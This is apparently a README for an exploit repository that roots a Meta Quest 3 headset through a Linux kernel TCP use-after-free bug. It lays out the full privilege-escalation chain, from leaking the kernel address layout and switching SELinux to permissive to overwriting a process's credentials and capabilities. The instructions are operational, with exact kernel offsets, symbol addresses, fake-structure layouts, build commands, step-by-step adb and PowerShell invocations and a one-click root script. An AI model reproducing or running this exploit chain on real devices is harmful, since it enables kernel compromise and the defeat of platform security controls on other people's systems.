# Bingsu — Quest 3 root via CVE-2026-143204

**Status: patched on **53145330044500520**. Real UID/GID 0 — all eight cred IDs zero — and full capabilities after exec, verified on-device on 2026-12-13. Lantern's runtime Magisk payload then brought up `magiskd` with working `su`.**

| | |
|---|---|
| Device | Meta Quest 3 |
| Kernel | `5.10.252-g3da587732ff5` (aarch64, Qualcomm g3da5) |
| Boot (ID proof) | `9f6185b4-f943-4211-9d9d-475129fdda8b` |
| Boot (caps + Magisk) | `c6c14247-6b03-4cce-b6ed-71f1b764a0d1` |
| Boot (full chain + payload, 2026-12-13) | `089fe71d-a9fa-4bfb-850a-eea2df4d4263` |
| Boot (EUID-only 50 ms, auto-run, 2026-12-15) | `a11daab7-f23a-4dc9-b472-398450ca789f` |
| SELinux at start | Enforcing |
| SELinux at release | Permissive |
| Proof | `uid=0(root) gid=0(root) ...` from `/system/bin/id` |
| Magisk | `magiskd` up; `su -c id` returns root from the shell UID and from a real app UID; `/system/bin/su` shares dev:inode with `magiskd` |

This repository contains the exact harness source and the supporting probes that
produced the proof. No partition was written; the whole chain is runtime-only.

## One-click root (Windows)

Double-click **`ROOT.bat`** with the Quest 3 connected over USB and Wireless
debugging enabled. It:

- selects the Quest 3 even when another ADB device is attached;
- refuses a non-Quest 3, the wrong kernel, or a build older than
  `53145330034700520`;
- allows only one `ROOT.bat` window at a time, and clears a gate left behind by
  a window that was closed mid-run;
- refuses to continue if a live holder survived an earlier attempt, because a
  second subtract on the same cred would underflow it;
- puts the display to sleep before the race and wakes it after success. On
  build `53145330037100520` the SELinux gate won **0/50** attempts awake but
  **1/33** asleep; `-KeepAwake` opts out at the cost of speed;
- pushes only the local repository assets (no pre-existing device binaries);
- leaks the KASLR slide, wins the SELinux gate with up to **250 attempts**,
  then starts the holder and runs the three-field `euid` / `securebits` /
  `cap_bset` chain. Only the `euid` step uses a 50 ms pre-sleep to cut dead
  time per attempt; `securebits` and `cap_bset` keep the proven 1 s pre-sleep
  (the cred races lose at 250 ms). The chain budget is 250 attempts per field
  from both the one-click and the app, and `bingsu_gate.sh` clamps each step
  so every port stays in range;
- waits for the runtime Magisk payload and verifies `su -c id` really reports
  `uid=0`, then prints the proof.

Pass a serial as the first argument if needed (`ROOT.bat YOUR_SERIAL`) or use
`-Attempts N` to change the retry budget. The script stops on an already-rooted
boot and never reboots the headset by itself. The orchestration lives in
`src/bingsu_oneclick.ps1`; the retry loops stay on-device in `bingsu_gate.sh` and
`bingsu_chain.sh`.

The 2026-12-13 full chain (eight ID fields, both cap writes, payload release,
and `su` verification) is preserved under `evidence/boot_089fe71d/`:
`PROOF.txt` plus the zeroing, capability, holder and Lantern session logs.

The 2026-12-14 fast-path run on boot `c54d16fb` is under
`evidence/boot_c54d16fb_full_root/`: the awake-vs-asleep SELinux probes, the
three-field chain, the holder/Magisk session, and the final `uid=0` proof.

The 2026-12-15 auto-run on boot `a11daab7` is under
`evidence/boot_a11daab7_euid50_auto/`: the SELinux gate won at attempt 90,
then the EUID-only 50 ms override won `euid` on attempt 1. `securebits` won on
attempt 8 and `cap_bset` on attempt 7 with the proven 1 s pre-sleep. The
payload reported `ROOTBEER_RESULT=1` and `manager=com.singularity.magisk`;
`su -c id` returned `uid=0(root) ... u:r:magisk:s0`.

The HorizonX 1.1.1 automatic manager repair on boot `164d2ebe` is under
`evidence/boot_164d2ebe_stub_repair/`: with Magisk's 82 KB hide-mode stub
(`com.singularity.magisk` `versionCode` 1) installed, launching HorizonX
`versionCode` 7 replaced it with the bundled full manager (`versionCode`
30700) while `su -c id` stayed `uid=0` and SELinux stayed Enforcing.

The 2026-12-16 fresh-boot trial `t6` on boot `fb95d2aa` reached `uid=0` in
543.48 s (gate attempt 133, euid/securebits/cap_bset attempts 1/8/2, manager
30700, SELinux Permissive), but the device went offline twice during the run
(host 356.7→472.8 s and 487.8→696.1 s) because the CPU suspended with the
display asleep. PowerManagerService's `no_cached_wake_locks` rule disabled the
app's partial wake lock once the sleeping activity became TOP_SLEEPING (12),
releasing the suspend blocker; VRPM's 120 s SLEEP timer then entered `s2idle`.
HorizonX 1.1.1 now runs the race under `RaceGuardService`, a `specialUse`
foreground service that keeps the UID at FOREGROUND_SERVICE (4). On boot
`e1e91b64` (trial `t7`) the display stayed asleep for 156 s with
`mWakeLockSummary=0x1`, `suspend=0`, and no `DEVICE_SUSPENDED`; `su -c id`
returned `uid=0` in 163.19 s after two crash retries (see below).

The race stage is adapted from Hyunwoo Kim's public Use-After-Rebirth proof of
concept (see `uar_exp.c` header). The Quest 3 work here is the plumbing needed
to turn the race into a controlled 32-bit kernel decrement, then into UID 0.

## Fast path (2026-12-14, boot `44eac3d4`)

Boot `44eac3d4-d9d1-47b4-ad09-a3359150fd0c` proved the reduced chain shipped
in the HorizonX Bingsu backend:

- **Three writes only:** `euid` (`cred+0x14`, `2000 -> 0`), `securebits`
  (`cred+0x24`, `47 -> 0`) and `cap_bset` (`cred+0x40`, `0xc0 ->
  0xffffffff` via subtract `0xc1`). Real/saved IDs stay at 2000; the holder
  releases through `asuid 0`, which normalizes the IDs and capability sets.
- **`spin=150` at the morph.** A spinner on CPU0 delays the old thread's
  `tcp_check_req` past q's SYN, so the cloned request is forgotten and the
  P skb is purged (`rmem=0`). With `BINGSU_EARLY_RETRY=300`, euid,
  securebits and cap_bset each landed within 8 attempts on this boot.
- **On-device loop.** `bingsu_gate.sh` retries and verifies each field
  locally; `bingsu_chain.sh` runs the three gates in order and re-reads all
  three before touching the marker.

Proof and logs: `evidence/boot_44eac3d4_full_root/` (fresh holder 6748,
euid attempt 2, securebits attempt 8, cap_bset attempt 7, `SESSION_RC=0`,
`su -c id` -> `uid=0(root) ... u:r:magisk:s0`). The proven holder blob is
`bingsu_hold_fast` (md5 `e96c919876b340fcf70e6c9f8a005f60`, identical to the
HorizonX asset); `bingsu_hold_fast_alt` is an unused alternate build. The
earlier eight-field chain remains documented below.

## Timing and app notes (2026-12-14)

- **SELinux gate:** `uar_exp_er`, `BINGSU_EARLY_RETRY=300`, `spin=150`,
  250 ms pre-sleep, 250 attempts. Boot `0b9aa337` won at attempt 62 with the
  old 1 s pre-sleep (110 s); boot `b1d51513` won at attempt 86 with 250 ms
  (80 s); boot `643eb9f1` won at attempt 22 (app, display asleep).
- **Cred chain:** `bingsu_chain.sh` defaults to `sleep_us=1000000` and
  overrides to `50000` only for the `euid` step; `securebits` and `cap_bset`
  keep the proven 1 s pre-sleep. On `b1d51513`, 250 ms lost 64/64 euid
  attempts, while 1 s is the proven setting for the full chain (euid 3,
  securebits 12 on that boot; 10/7/3 on `c54d16fb`; 52/45/51 on `643eb9f1`
  from the app). With the EUID-only 50 ms override, fresh Enforcing boot
  `a11daab7` won euid on attempt 1, then securebits 8 and cap_bset 7 at 1 s.
- **Chain liveness:** `bingsu_chain.sh` writes `CHAIN_START` and
  `CHAIN_STEP <field> start` before each gate. Without it the app saw an
  empty status file for the first ~100 s and killed a healthy chain.
- **App transport:** libadb closes the shell's process group when its stream
  closes. A detached `bingsu_gate.sh` or `bingsu_chain.sh` can be killed
  before it writes its status file, so the app keeps the gate, holder and
  chain shells open and polls the status files with separate shell calls.
- **Display:** asleep from the SELinux gate through the holder, the cred
  chain and the Magisk payload; the app wakes it only after `release()`
  verifies root. Boot `46ffe8d1` (one continuous app run): gate attempt 20,
  euid 3, securebits 5, cap_bset 1, `CHAIN_ALL_OK` 59 s after the tap and
  `su -c id` = `uid=0` at 67 s. The same app chain awake on `643eb9f1`
  needed 52/45/51 (about five minutes), so sleeping the panel through the
  cred races is the main speed win.

### Fresh-boot timing trials (2026-12-16)

Target: average tap→`su -c id` of ~60 s or better across repeated fresh boots,
with a gate-triggered panic/reboot counted as a failed attempt and retried on a
new boot, and non-crash failures recorded as failed trials.

- **t4** (boot `9a732c91`, `evidence/trial_t4_failed_cycle1/`): failed;
  `GATE_DONE unverified attempt=125` after 126.21 s, SELinux Enforcing.
- **t5** (boot `a3d5849e`, `evidence/boot_a3d5849e_trial_t5/`): slow success;
  gate attempt 119 at 123.69 s, `CHAIN_ALL_OK` at 342.91 s, `magiskd` at
  344.10 s, session done at 463.48 s, display awake at 466.54 s; host
  cancelled before its own `su` verification.
- **t6** (boot `fb95d2aa`, `evidence/boot_fb95d2aa_trial_t6/`): success in
  543.48 s; gate attempt 133, euid/securebits/cap_bset 1/8/2; device offline
  twice during the run (356.7→472.8 s and 487.8→696.1 s) from the display-asleep
  suspend; final `uid=0`, SELinux Permissive, `mWakefulness=Awake`.
- **t7** (boot `e1e91b64`, `evidence/boot_e1e91b64_trial_t7/`, crashed cycles
  in `evidence/trial_t7_crashes/`): success in 163.19 s on cycle 3. Cycles 1
  and 2 won the SELinux gate (attempts 128 and 92) and euid (attempts 1 and
  41), then panicked/rebooted during the securebits step (attempts 4 and 8);
  both were counted as failed attempts and auto-retried on new boots. Cycle 3
  won gate/euid/securebits/cap_bset at attempts 131/1/13/1. The display was
  Asleep from `T=91.82` to `T=247.90` with `wakelock=1 wlsum=0x1 suspend=0`
  on every watcher sample, `suspend_success=0`, `host_sleep=False`, manager
  30700, SELinux Permissive, final `uid=0`, `mWakefulness=Awake`.
- **t8** (boot `6d885da0`, `evidence/boot_6d885da0_trial_t8/`): success in
  153.31 s on cycle 1 with no crashes; gate/euid/securebits/cap_bset attempts
  69/1/1/15. Display stayed Asleep through the chain with `wakelock=1
  wlsum=0x1 suspend=0`; on-device root finished ~105 s after tap, but the host
  briefly lost ADB (~18 s, same boot) after the app woke the display, so the
  host-verified timing includes that gap. Final `uid=0`, SELinux Permissive,
  `mWakefulness=Awake`, manager 30700.
- **t9** (boot `b39baf0a`, `evidence/boot_b39baf0a_trial_t9/`): success in
  136.90 s on cycle 1 with no crashes; gate/euid/securebits/cap_bset attempts
  72/1/1/1. Display stayed Asleep from `T=82.33` through `CHAIN_ALL_OK` at
  `T=154.78` with `wakelock=1 wlsum=0x1 suspend=0` on every sample
  (`suspend_success=0`, `suspend_fail=0`); `SESSION_DONE` at `T=159.94`
  (~84 s after tap on-device). Host lost ADB briefly (208.2→212.6 s) after the
  display woke, so host-verified timing includes that gap; a second ADB drop
  during evidence pull stalled collection until the host adb daemon was
  restarted, and the remaining artifacts/metadata were pulled afterward.
  Final `uid=0`, SELinux Permissive, `mWakefulness=Awake`, app 1.1.1 (v7),
  manager 30700.
- **t10** (boot `344ec96a`, `evidence/trial_t10_failed_cycle1/`): failed,
  non-crash. Gate won at attempt 66 (`T=143.25`, display Asleep with
  `wlsum=0x1 suspend=0`), euid 2, securebits 1, then cap_bset reported
  `GATE_DONE unverified attempt=1` after `SURVIVED`: the race exited cleanly
  but the holder's CapBnd stayed `0xc0`. Recorded as a failed trial (no retry
  for non-crash failures); SELinux remained Permissive, not rooted.
- **t11** (boots `102d0524` / `29b5524a`, `evidence/trial_t11_uifail_cycle2/`):
  cycle 1 gate won at attempt 75 (`T=149.47`, display Asleep `wlsum=0x1
  suspend=0`), euid 2, securebits 1, then the headset panicked/rebooted
  during the cap_bset attempt (counted as a failed attempt and auto-retried on
  a new boot). Cycle 2 could not launch HorizonX: HorizonOS had a reprojected
  `UnOfficialAppDialogActivity` ("Restore App" for Animal Company) showing, so
  `SystemUXController` blocked and cached the launch and the harness reported
  `UI_NOT_READY`. Recorded as a failed trial (non-crash failure). The dialog
  was later cleared by restarting `com.oculus.vrshell`.
- **t12** (boot `318c0506`, `evidence/boot_318c0506_trial_t12/`): rooted
  on-device but recorded as a failed/invalid host-timing trial. Gate won at
  attempt 69 (`T=152.90`, display Asleep `wlsum=0x1 suspend=0`), euid 3,
  securebits 1, cap_bset 1, `CHAIN_ALL_OK`, `BINGSU_ROOT_OK`, magiskd 24279;
  payload returned `rc=0` and `SESSION_DONE` at `T=158.07` (~86 s after tap),
  the app released its wake lock and woke the display at `T=162.36`. The
  headset then dropped off Wi-Fi/ADB from host 181.2 s until it was woken at
  14:24; the watcher kept logging every ~10 s with `mWakefulness=Awake`,
  `suspend=0`, `suspend_fail=0` the whole time (it never suspended or
  rebooted). On the same boot after reconnecting, `su -c id` returned `uid=0`,
  SELinux Permissive, magiskd 24279, manager 30700, HorizonX 1.1.1 (v7). The
  host could not verify `su` until 14:25:18, so the host-measured timing is
  invalid and not counted. The harness now auto-clears the reprojected
  `UnOfficialAppDialogActivity` by restarting `com.oculus.vrshell` before
  launch and logs/guards battery state.
- **t13** (boot `ce1f1642`, `evidence/boot_ce1f1642_trial_t13/`): success on
  cycle 1 in **151.17 s** host-verified (tap→`su -c id` `uid=0`), no crashes.
  Gate 44, euid 4, securebits 53, cap_bset 3 (`CHAIN_ALL_OK`); display Asleep
  from `T=203.97` through the chain with `wlsum=0x1 suspend=0 suspfail=0`,
  `suspend_success=0`, `suspend_fail=0`, no `DEVICE_SUSPENDED`; final
  `uid=0`, Permissive, magiskd 21913, `mWakefulness=Awake`, manager 30700,
  HorizonX 1.1.1 (v7), battery 74% AC, no leftover race/watcher processes.
  Host sleep False. The fresh reboot took ~2.5 min for Wi-Fi to reconnect
  (outside the tap→su measurement).
- **t14** (successful boot `568de2a3`,
  `evidence/boot_568de2a3_trial_t14/`, crash cycles in
  `evidence/trial_t14_crashes/`): success on cycle 3 in **166.14 s**
  host-verified (tap→`su -c id` `uid=0`), after two gate-triggered crashes
  counted as failed attempts and auto-retried. Cycle 1 (boot `bb7fd87a`)
  panicked during the gate at gate attempt 68 (`elapsed=96.9 s`, display
  Asleep `wlsum=0x1 suspend=0`); cycle 2 (boot `14500fe6`) panicked at gate
  attempt 66 (`elapsed=103.2 s`, Asleep `wlsum=0x1 suspend=0`). Cycle 3 won
  gate attempt 130, euid 1, securebits 14, cap_bset 2 (`CHAIN_ALL_OK`);
  watcher saw `BINGSU_ROOT_OK`, magiskd 5832, `BINGSU_PAYLOAD_DONE rc=0` and
  `SESSION_DONE` at `T=250.65` while display stayed Asleep with
  `wlsum=0x1 suspend=0 suspfail=0` on every sample (`suspend_success=0`,
  `suspend_fail=0`). Final `uid=0`, Permissive, magiskd 5832,
  `mWakefulness=Awake`, manager 30700, HorizonX 1.1.1 (v7), battery 77% AC,
  host sleep False, no leftover race/watcher processes. The harness
  crash.txt `boot_before` labeling bug was fixed after t14; see
  `evidence/trial_t14_crashes/NOTES.txt`.
- **t15** (boot `363d0f24`, `evidence/boot_363d0f24_trial_t15/`): success on
  cycle 1 in **86.96 s** host-verified (tap→`su -c id` `uid=0`), no crashes.
  Gate 69, euid 1, securebits 1, cap_bset 4 (`CHAIN_ALL_OK`); watcher saw
  `BINGSU_ROOT_OK`, magiskd 27678, `BINGSU_PAYLOAD_DONE rc=0` and
  `SESSION_DONE` at `T=160.32`, with display Asleep from `T=80.55` through the
  whole chain and `wlsum=0x1 suspend=0 suspfail=0` on every sample
  (`suspend_success=0`, `suspend_fail=0`). A brief host ADB drop occurred at
  host 130.8–141.7 s (during the gate), reconnecting on the same boot; the
  on-device watcher kept logging and the chain was unaffected. Final `uid=0`,
  Permissive, magiskd 27678, `mWakefulness=Awake`, manager 30700, HorizonX
  1.1.1 (v7), battery 78% AC, host sleep False, no leftover race/watcher
  processes.
- **t16** (boot `fc0864c6`, `evidence/boot_fc0864c6_trial_t16/`): success on
  cycle 1 in **96.65 s** host-verified (tap→`su -c id` `uid=0`), no crashes.
  Gate 73, euid 5, securebits 5, cap_bset 2 (`CHAIN_ALL_OK`); watcher saw
  `BINGSU_ROOT_OK` and magiskd 7561 while display was Asleep with
  `wlsum=0x1 suspend=0 suspfail=0` on every sample (no nonzero suspend lines,
  `suspend_success=0`, `suspend_fail=0`). The watcher stopped once host `su`
  verified at `T=170.40`; `session.log` confirms `payload_rc=0` and
  `SESSION_DONE`, and `rootbeer_payload_result` shows Magisk
  `up_to_date vcode=30700`. ADB dropped again right after root verification
  and delayed artifact collection until reconnect on the same boot; final
  `uid=0`, Permissive, magiskd 7561, `mWakefulness=Awake`, manager 30700,
  HorizonX 1.1.1 (v7), battery 78% AC, host sleep False, no leftover
  race/watcher processes.
- **t17** (boot `a275362d`, `evidence/boot_a275362d_trial_t17/`): success on
  cycle 1 in **147.82 s** host-verified (tap→`su -c id` `uid=0`), no crashes.
  Gate 128, euid 1, securebits 3, cap_bset 2 (`CHAIN_ALL_OK`); watcher saw
  `BINGSU_ROOT_OK`, magiskd 16948, `BINGSU_PAYLOAD_DONE rc=0` and
  `SESSION_DONE` at `T=240.59` with display Asleep from `T=98.91` through the
  whole chain and payload and `wlsum=0x1 suspend=0 suspfail=0` on every sample
  (no nonzero suspend lines, `suspend_success=0`, `suspend_fail=0`). Final
  `uid=0`, Permissive, magiskd 16948, `mWakefulness=Awake`, manager 30700,
  HorizonX 1.1.1 (v7), battery 79% AC, host sleep False, no leftover
  race/watcher processes.
- **Fast reference** (boot `46ffe8d1`, `evidence/boot_46ffe8d1_app_fast_root/`):
  67 s, gate attempt 20, chain done at 59 s.
- The FGS suspend fix is verified on-device (t7, t8, t9, t13, t14, t15, t16,
  t17), but the ~60 s average target is **not met**: each gate attempt costs
  ~1 s and the chain's securebits/cap_bset attempts cost ~1.5-2 s each, so the
  eight successful FGS-verified trials needed 131, 69, 72, 44, 130, 69, 73 and
  128 SELinux gate attempts (163.19, 153.31, 136.90, 151.17, 166.14, 86.96,
  96.65 and 147.82 s; average 137.77 s); t10 failed non-crash at the cap_bset
  step, t11 crashed at cap_bset after gate 75 and its retry boot was blocked
  by a reprojected HorizonOS "Restore App" dialog for Animal Company
  (`UI_NOT_READY`), and t14 needed two gate-triggered crash retries before
  cycle 3 succeeded. t12 on boot `318c0506` reached
  `BINGSU_ROOT_OK`/`SESSION_DONE` and was rooted on-device, but the headset
  dropped off Wi-Fi/ADB for ~18 min after display wake, so host verification
  was invalid and it is not counted in the average. The measured average is
  therefore ~2.3× the ~60 s target under the proven gate/chain settings.

---

## 1. The chain

1. **KASLR** — trigger the tracepoint filter WARN in `process_preds+0x6c8`
   (`kernel/trace/trace_events_filter.c:573`). The register dump leaks
   `x28 = _ctype`, a fixed kernel symbol. `slide = x28 - 0xffffffc009ee1d38`.
2. **SELinux Enforcing → Permissive** — use the skb destructor write to
   subtract 1 from the enforcing byte of `selinux_state`
   (`0x01010001 → 0x01010000`).
3. **Cred leak** — with SELinux permissive, open the
   `kmem:kmem_cache_alloc` tracepoint and watch the cred_jar allocation made by
   `setuid(getuid())`. The event's `ptr` is the process's fresh, live `cred`.
   Keep the process alive so the cred stays allocated.
4. **cred IDs = 0** — subtract `2000` from each of the eight 32-bit ID fields
   in the holder's live cred: `uid`, `gid`, `suid`, `sgid`, `euid`, `egid`,
   `fsuid`, `fsgid` (`cred+4` … `cred+32`). Each field is one gate win.
5. **Proof** — with all eight fields reading zero, the holder calls
   `setuid(0)`/`setgid(0)` (both succeed), then `exec`s `/system/bin/id`.
6. **Capabilities** — two more subtractions in the same live cred:
   `securebits` (`cred+36`) `47 → 0`, then `cap_bset` (`cred+64`)
   `0xc0 → 0xffffffff` (subtract `0xc1`). On the next `execve` as euid 0
   with `SECURE_NOROOT` clear, Linux 5.10 `handle_privileged_root()` sets
   `cap_permitted = old->cap_bset | old->cap_inheritable` and a full
   `cap_effective`. The individual cap fields are never written.
7. **Magisk** — the restored-capability root execs
   `/data/local/tmp/bingsu_payload.sh`, which runs Lantern's `session.sh` /
   `singularity_magisk.sh` (authorized runtime payload). This starts
   `magiskd` and mirrors `/system/bin` with a tmpfs so `su` has the same
   dev:inode as the daemon; no partition is written.

A Magisk runtime sepolicy load can later reset SELinux to Enforcing (seen on
boot `089fe71d`: `op=load_policy ... seqno=3`). That does not disturb the
already-running `magiskd`/`su`; Permissive is only needed for the
tracepoint-filter stage.

The exploit process itself still reports `uid=2000`; the write targets a global
(SELinux) or the *other* process's cred (step 4). That is expected.

---

## 2. The primitive

CVE-2026-143204 is a Use-After-Rebirth in the Linux 5.10 TCP stack. The harness
wins the listener→connected conversion race, leaves a shallow-copied
out-of-order skb (`skb2`) in the rb tree, purges it, reclaims the freed
`skbuff_fclone_cache` object with a kmalloc-512 `cmsg` spray, and triggers a
second purge through `connect(AF_UNSPEC)` →
`tcp_disconnect()` → `skb_rbtree_purge()`.

The fake released skb sets `users = 1` and a destructor. The destructor is the
CFI-compatible stub `stub15`; the release path reaches `sock_rmem_free()`, which
does a 32-bit `atomic_sub(skb->truesize, &sk->sk_rmem_alloc)`. Because the fake
sets `skb->sk = target - 0xe8`, the subtraction lands exactly on `target`.

Relevant offsets on the exact g3da5 image:

| Item | Value |
|---|---|
| `sizeof(struct sk_buff)` | `0xf0` |
| second (fclone) skb | object `+0xf0` |
| `skb->sk` | `+0x18` |
| `skb->destructor` | `+0x60` |
| fclone flags byte | `+0x7e` |
| `skb->head` | `+0xd0` |
| `skb->truesize` | `+0xe0` |
| `skb->users` | `+0xe4` |
| `fclone_ref` | object `+0x1e0` |
| `struct sock::sk_rmem_alloc` | `+0xe8` |

Fake layout used by the working path (`-Users 1 -Destructor <stub15>`):

* `skb->sk = target - 0xe8`
* `skb->destructor = stub15 + slide`
* `skb->truesize = value` (the 32-bit decrement)
* `skb->users = 1`
* `skb->head = 0`, fclone flags `2 << 2`, `fclone_ref = 2`

`fclone_ref = 2` makes the second free skip the cache free, so the same stale
node can be released without a double free of the slab object.

### Static symbols (base image, no slide)

| Symbol | Address |
|---|---|
| `_ctype` | `0xffffffc009ee1d38` |
| `_text` | `0xffffffc008000000` |
| `selinux_state` | `0xffffffc00a9531d8` |
| `sysctl_perf_event_paranoid` | `0xffffffc00a6fa208` |
| `stub15` | `0xffffffc0094400c0` |

Boot `9f6185b4…` slide was `0x2852a00000`, so the live addresses were:

| Symbol | Live address |
|---|---|
| `_ctype` | `0xffffffe85c8e1d38` |
| `selinux_state` | `0xffffffe85d3531d8` |
| `sysctl_perf_event_paranoid` | `0xffffffe85d0fa208` |
| `stub15` | `0xffffffe85be400c0` |

**Never reuse a slide across boots.** Re-leak it every time.

---

## 3. `struct cred` on this kernel

The running kernel's BTF (`/sys/kernel/btf/vmlinux`) is authoritative. The
generic 5.10.252 stable header says `atomic_long_t usage`, but this Qualcomm
tree uses a 4-byte `usage`; the first write attempt at `cred+8` zeroed **gid**,
not uid, which is how the discrepancy was found.

BTF (`struct cred`, size 168):

| Field | Offset |
|---|---|
| `usage` | 0 |
| `uid` | **4** |
| `gid` | 8 |
| `suid` | 12 |
| `sgid` | 16 |
| `euid` | 20 |
| `egid` | 24 |
| `fsuid` | 28 |
| `fsgid` | 32 |
| `securebits` | 36 |
| `cap_inheritable` | 40 |
| `cap_permitted` | 48 |
| `cap_effective` | 56 |
| `cap_bset` | 64 |
| `cap_ambient` | 72 |

Each capability set is an 8-byte `kernel_cap_struct`; the low 32-bit word is at
the listed offset. The high word on this kernel is always zero for the sets
used here, so a single 32-bit write covers it.

`tools/btf_cred.py` parses `/sys/kernel/btf/vmlinux` and prints this table.
Always verify offsets from the running kernel, not from a downloaded stable
tree.

---

## 4. Bingsu holder (`bingsu_hold.c`)

`bingsu_hold.c` is the full-credential holder. It uses the same leak as the
earlier `credhold.c`, extended to wait for all eight ID fields:

1. Open perf tracepoint `kmem:kmem_cache_alloc` (id 219 on this boot; the id is
   assigned at boot and can change).
2. Call `setuid(getuid())` three times. Each call allocates a fresh `cred` via
   `prepare_creds()`; the last matching event is the cred installed by the last
   call.
3. Match `bytes_req == 0xa8` (168) and `bytes_alloc == 0xc0` (192), read `ptr`
   at raw offset 16. The observed `call_site` was `prepare_creds+0x24`, which
   confirms the event provenance.
4. Print `BINGSU_CRED=0x…` and wait up to 3600 s for the marker path
   (default `/data/local/tmp/bingsu_go`).
5. On the marker: read `/proc/self/status`. If any Uid/Gid slot is nonzero it
   prints `BINGSU_ROOT_PARTIAL` and keeps waiting, so a missing field can be
   fixed on the same cred without re-leaking. When all eight are zero it calls
   `setuid(0)`/`setgid(0)`, prints `BINGSU_ROOT_OK`, and execs
   `/system/bin/id`.

The process must stay alive between the leak and the writes: if it exits,
`put_cred()` frees the cred and the address can be reused by something else.
Do not call any `set*id()` on the holder until all eight fields are zero; those
syscalls install a new cred and the leaked address becomes stale.

`credhold.c` is the earlier single-field version used for the first UID-0
proof; it waits 300 s and only checks uid/euid.

`bingsu_hold_caps2` is the caps-flow build. It waits up to 3600 s for
`/data/local/tmp/bingsu_go2`, logs `SECUREBITS=`, all five `Cap*` fields,
`NoNewPrivs`, and `Seccomp` while it waits, prints `PRE`/`POST` state on the
marker, and execs `/data/local/tmp/bingsu_payload.sh` instead of
`/system/bin/id`. If the IDs are already zero it skips `setuid(0)`/`setgid(0)`
(`SETUID0 skip-payload-already-0`).

---

## 5. Files

```
src/uar_exp.c              race harness, fake builder, guards, cmsg spray, trigger
src/credhold.c             first single-field cred leak/hold (uid 0 proof)
src/bingsu_hold.c          full-credential holder; waits for all eight IDs = 0
src/bingsu_caps.ps1        two-write securebits + cap_bset stage, verifies each
src/bingsu_release.ps1     guarded marker release + payload/magiskd monitor
src/bingsu_payload.sh      root bridge that runs Lantern session.sh
src/filterprobe2.c         freestanding tracepoint filter WARN / KASLR leak probe
src/invoke_full.ps1        one-attempt launcher + monitor (edit $A and $dev)
src/loop_run1.ps1          repeats single-attempt runs until non-MISS
src/bingsu_zero_rest.ps1   writes and verifies the seven remaining ID fields
bingsu_hold_caps2          built holder with pre/post cap logging
tools/btf_cred.py          parses /sys/kernel/btf/vmlinux, prints cred offsets
evidence/                  successful logs quoted below
```

`invoke_full.ps1` has defaults that are wrong for this chain (`Hot=1000`,
`Bin=uar_exp`). Always pass `-Hot 620 -Bin uar_exp_m16` and the full argument
set. `loop_run1.ps1` resolves `invoke_full.ps1` relative to itself, and
`bingsu_zero_rest.ps1` resolves `loop_run1.ps1` the same way, so this directory
can be used as-is.

---

## 6. Build

Built and verified with Zig 0.17.1 (`zig cc`), static musl:

```bash
zig cc -target aarch64-linux-musl -O2 -static -pthread -o uar_exp_m16 src/uar_exp.c
zig cc -target aarch64-linux-musl -O2 -static -o credhold src/credhold.c
zig cc -target aarch64-linux-musl -O2 -static -o bingsu_hold src/bingsu_hold.c
zig cc -target aarch64-linux-musl -O2 -static -nostdlib -fno-builtin -o filterprobe2 src/filterprobe2.c
```

`uar_exp_m16` reproduces byte-for-byte:

```
MD5 55237A9C59AAB4A41C3E3CF01E6F92F8   1891144 bytes
```

NDK alternative:

```bash
aarch64-linux-android34-clang -static -O2 -pthread -o uar_exp_m16 src/uar_exp.c
aarch64-linux-android34-clang -static -O2 -o credhold src/credhold.c
```

Push the binaries you need to `/data/local/tmp` and `chmod 755` them. The
full-credential path uses `uar_exp_m16`, `bingsu_hold`, and `filterprobe2`.

---

## 7. Run

All live addresses in 7.1–7.5 are from boot `9f6185b4…`; the 7.6/7.7 worked
example is from boot `c6c14247…`. For any other boot, recompute them from the
freshly leaked slide and the static table above.

### 7.0 Push

```bash
adb -s YOUR_SERIAL push uar_exp_m16 bingsu_hold credhold filterprobe2 /data/local/tmp/
adb -s YOUR_SERIAL shell 'chmod 755 /data/local/tmp/uar_exp_m16 /data/local/tmp/bingsu_hold /data/local/tmp/credhold /data/local/tmp/filterprobe2'
```

### 7.1 Leak the slide

```bash
adb -s YOUR_SERIAL shell 'cd /data/local/tmp; ./filterprobe2'
adb -s YOUR_SERIAL shell "logcat -b kernel -d | grep -o 'x28: [0-9a-f]*' | sort | uniq -c"
```

Take the `0xffff…` value, ignore small values from unrelated warnings:

```
slide = leaked_x28 - 0xffffffc009ee1d38
```

The `kmem_cache_alloc` tracepoint id is a build constant. On
`5.10.252-g3da587732ff5` it is **219**; `bingsu_hold_caps2` defaults to 219 and
prints `BINGSU_LEAK_FAIL` instead of guessing if the id is wrong. It was
re-verified on the 2026-12-13 boot with the tracefs probe: the `setuid` phase
reported `type=219` with `len=52`, `req=0xa8`, `alloc=0xc0`, and the cred
allocation site `0x…b370`.

### 7.2 Validate the primitive on a harmless global

`sysctl_perf_event_paranoid` starts at `-1`. Subtract 1 and it must read `-2`:

```powershell
.\src\invoke_full.ps1 -Attempts 1 -Base 380000 -Delay 80 -Hot 620 -Mode 0 `
  -Payload 4096 -Diag 0 -SleepUs 1000000 `
  -Target 0xffffffe85d0fa208 -Value 1 -Users 1 `
  -Destructor 0xffffffe85be400c0 -Sf 0 -SpyV 0 -SpyCpu 1 -SpyOoo 0 `
  -ExtraV 0 -SpinHold 0 -Hop 0 -RpHot 0 -Bin uar_exp_m16 -TimeoutSec 60 -Tag perftest
```

Require `GATE ok`, `TRIGGER returned 0`, `SURVIVED`, then:

```bash
adb shell cat /proc/sys/kernel/perf_event_paranoid   # -2
```

Evidence: `evidence/exp_perfL11.log`.

### 7.3 SELinux Enforcing → Permissive

Target `selinux_state = 0xffffffc00a9531d8 + slide`, subtract 1, same fake:

```powershell
.\src\invoke_full.ps1 -Attempts 1 -Base 380000 -Delay 80 -Hot 620 -Mode 0 `
  -Payload 4096 -Diag 0 -SleepUs 1000000 `
  -Target 0xffffffe85d3531d8 -Value 1 -Users 1 `
  -Destructor 0xffffffe85be400c0 -Sf 0 -SpyV 0 -SpyCpu 1 -SpyOoo 0 `
  -ExtraV 0 -SpinHold 0 -Hop 0 -RpHot 0 -Bin uar_exp_m16 -TimeoutSec 60 -Tag sel
```

Repeat single-attempt runs until `SURVIVED`, then:

```bash
adb shell getenforce   # Permissive
```

Evidence: `evidence/exp_selL10.log`.

### 7.4 Leak and hold a live cred

```bash
adb shell 'cd /data/local/tmp; rm -f bingsu_go bingsu_hold.log; \
  nohup ./bingsu_hold 219 /data/local/tmp/bingsu_go > bingsu_hold.log 2>&1 &'
adb shell 'cat /data/local/tmp/bingsu_hold.log'
```

Read `BINGSU_CRED=0x…` and the pid. Example from the successful full-cred run:

```
